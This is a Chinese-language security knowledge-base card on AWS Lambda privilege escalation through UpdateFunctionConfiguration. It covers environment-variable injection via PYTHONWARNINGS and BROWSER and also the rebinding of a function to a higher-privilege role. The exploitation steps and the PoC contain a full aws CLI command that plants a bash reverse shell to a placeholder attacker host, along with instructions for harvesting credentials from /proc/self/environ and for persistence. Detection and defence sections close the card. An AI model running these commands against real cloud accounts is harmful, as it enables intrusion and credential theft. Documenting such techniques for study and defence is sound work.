---
id: cloud-cloud-iam-lambda-updatefunctionconfiguration-env-injection
title: lambda:UpdateFunctionConfiguration 提权：PYTHONWARNINGS+BROWSER 环境变量注入命令执行，或改绑高权限角色
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: lambda-updatefunctionconfiguration-env-injection-privesc
tags:
- cloud
- aws
- iam
- lambda
- privilege-escalation
- environment-variable
- code-execution
- serverless
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1058
  verified_at: '2026-12-11T02:51:41+08:00'
  notes: 原文仅给PYTHONWARNINGS+BROWSER注入命令与改绑角色机制描述、无执行截图，卡片已如实注明未实测且confidence medium，机制与官方API语义一致；无来源泄漏
url: /docs/cloud/cloud-iam/cloud-cloud-iam-lambda-updatefunctionconfiguration-env-injection/
draft: false
kb_aliases:
- UpdateFunctionConfiguration 提权
- lambda:UpdateFunctionConfiguration
- PYTHONWARNINGS BROWSER 注入
- Lambda 环境变量注入
- antigravity 模块命令执行
- Lambda 改绑角色提权
---

## 一句话结论

`lambda:UpdateFunctionConfiguration` 允许修改既有函数的配置：一是写入恶意环境变量，利用 Python 的 `PYTHONWARNINGS` 警告过滤器强制导入 `antigravity` 模块、再由 `webbrowser` 执行 `BROWSER` 环境变量中的命令，函数下次被调用时即在解释器启动阶段执行任意命令；二是把函数 Role 改绑为更高权限角色（需 `iam:PassRole`），调用后函数以新角色运行，读取 `/proc/self/environ` 即可拿到新角色的临时凭证。

## 原理

- **配置即代码执行面**：函数配置（环境变量、角色、Handler 等）由 `UpdateFunctionConfiguration` 修改，作用于下一次执行环境。攻击者不需要改代码，只需改配置就能改变函数行为。
- **PYTHONWARNINGS + BROWSER 的注入机理**：Python 解释器启动时按 `PYTHONWARNINGS` 解析警告过滤器，其格式允许指定触发警告的模块；`all:0:antigravity.x:0:0` 会在启动阶段强制导入 `antigravity` 模块。`antigravity` 导入时调用 `webbrowser.open(...)`，而 `webbrowser` 优先执行 `BROWSER` 环境变量指定的命令。于是把 `BROWSER` 设为反弹 shell/外带命令（以 `#%s` 结尾吸收后续参数），函数进程一启动就执行命令。该手法依赖 Python 运行时（Lambda 的 python3.x 环境满足）。
- **改绑角色的机理**：`Role` 字段决定函数执行身份与注入的临时凭证。若攻击者有 `iam:PassRole` 且能把高权限角色传给 Lambda，`update-function-configuration --role <高权限角色>` 后调用函数，`/proc/self/environ` 中的 `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN` 即属于新角色——与“创建新函数”殊途同归，但复用既有函数、更隐蔽。
- **为何仍是提权**：配置修改权限通常被视为“运维配置”而低估其安全影响，但环境变量注入等价于任意代码执行，角色改绑等价于身份切换；两者都让攻击者越过原有权限边界。
- **生效时机**：配置更新后，AWS 会滚动更新执行环境；旧执行环境中的进程不会立即读取新配置，需等下一次冷启动/调用重建环境后生效。

## 触发条件

- 当前身份具备 `lambda:UpdateFunctionConfiguration`。
- **环境变量注入路线**：函数为 Python 运行时（如 python3.x），且攻击者能触发或等待函数被调用。
- **改绑角色路线**：额外具备 `iam:PassRole`（且 `iam:PassedToService` 条件允许 lambda），存在信任 `lambda.amazonaws.com` 的高权限角色。
- Lambda 能出网外带凭证/回连（环境变量注入的反弹 shell 也需出网）。
- 未被 SCP/permissions boundary 或组织级配置保护（如禁止修改环境变量）阻断。

## 利用步骤

1. **确认目标**：`aws lambda list-functions` 找 Python 运行时、绑定较高权限角色的函数。
2. **路线一：环境变量注入**
   `aws lambda update-function-configuration --function-name <func> --environment "Variables={PYTHONWARNINGS=all:0:antigravity.x:0:0,BROWSER=\"/bin/bash -c 'bash -i >& /dev/tcp/<attacker>/<port> 0>&1' & #%s\"}"`
   然后触发函数（`aws lambda invoke` 或等待事件源），解释器启动时执行 `BROWSER` 中的命令。
3. **路线二：改绑角色**
   `aws lambda update-function-configuration --function-name <func> --role arn:aws:iam::<acct>:role/<higher-priv-role>`
   触发函数并读取 `/proc/self/environ`（可配合已被篡改的代码外带），用新角色的临时凭证调用 API。
4. **验证**：攻击者端收到反弹 shell 或环境变量；`aws sts get-caller-identity` 确认角色身份。
5. **清理/维持**：按授权范围恢复原配置；保留恶意环境变量则函数每次冷启动都会执行，构成持久化。

## PoC

```bash
# 路线一：环境变量注入（原文给出的命令，利用 PYTHONWARNINGS 强制导入 antigravity，
# 由 webbrowser 执行 BROWSER 中的反弹 shell 命令）
aws --profile none-priv lambda update-function-configuration \
  --function-name <func-name> \
  --environment "Variables={PYTHONWARNINGS=all:0:antigravity.x:0:0,BROWSER=\"/bin/bash -c 'bash -i >& /dev/tcp/<attacker>/18755 0>&1' & #%s\"}"
```

```bash
# 路线二：改绑高权限角色（需 iam:PassRole）
aws lambda update-function-configuration --function-name <func-name> \
  --role arn:aws:iam::<acct>:role/<higher-priv-role>
aws lambda invoke --function-name <func-name> out.txt
```

说明：原文对路线一仅给出上述命令与“执行函数时会导入环境变量并执行命令”的原理说明，未附执行结果截图；路线二在原文仅为“可改绑更高权限角色进而提权”的机制描述，未给出实测。两路线均按 AWS 官方 API 语义与 HackTricks 同类记录整理，未在本库复跑。

## 变体与关联

- **其他环境变量注入点**：Node.js 运行时可用 `NODE_OPTIONS`（如 `--require`）加载恶意模块；Ruby 可用 `RUBYOPT`；Shell 包装的运行时可用 `BASH_ENV` 等。本质都是“运行时启动阶段读取的环境变量”。
- **代码替换路线**：直接改代码见 [[cloud-cloud-iam-lambda-updatefunctioncode-invoke-credential]]；创建新函数见 [[cloud-cloud-iam-lambda-passrole-createfunction-env-credential]]。
- **凭证使用**：拿到角色临时凭证后的横向见 [[cloud-cloud-iam-lambda-runtime-temp-credential-ec2-ssm]]。
- **持久化**：恶意环境变量在函数每次冷启动时生效，且不易在代码审计中发现；可长期潜伏。
- **边界**：非 Python 运行时 `PYTHONWARNINGS`/`BROWSER` 无效（需换对应运行时变量）；环境变量大小有配额限制；改绑角色需要 PassRole 且目标角色信任 Lambda；SCP 或组织策略禁止修改配置时失败；执行环境未重建时注入暂不生效。

## 检测与防御

- **CloudTrail**：监控 `UpdateFunctionConfiguration` 事件，重点关注新增/修改 `Environment.Variables` 中包含 `PYTHONWARNINGS`、`BROWSER`、`NODE_OPTIONS`、`RUBYOPT`、`BASH_ENV` 等危险键，以及 `Role` 字段的变更；关注非发布流水线身份的配置更新。
- **配置基线**：对函数配置做基线比对（环境变量键值、角色 ARN），变更即告警；环境变量中禁止出现命令执行类变量。
- **权限**：`lambda:UpdateFunctionConfiguration` 仅授予发布流水线；`iam:PassRole` 加 `iam:PassedToService` 条件并限定角色 ARN；用 SCP 限制高危配置修改。
- **网络**：限制 Lambda 出网，阻断反弹 shell 与凭证外带。
- **响应**：恢复函数配置、轮换被窃角色凭证、排查该函数近期调用记录与下游资源访问。
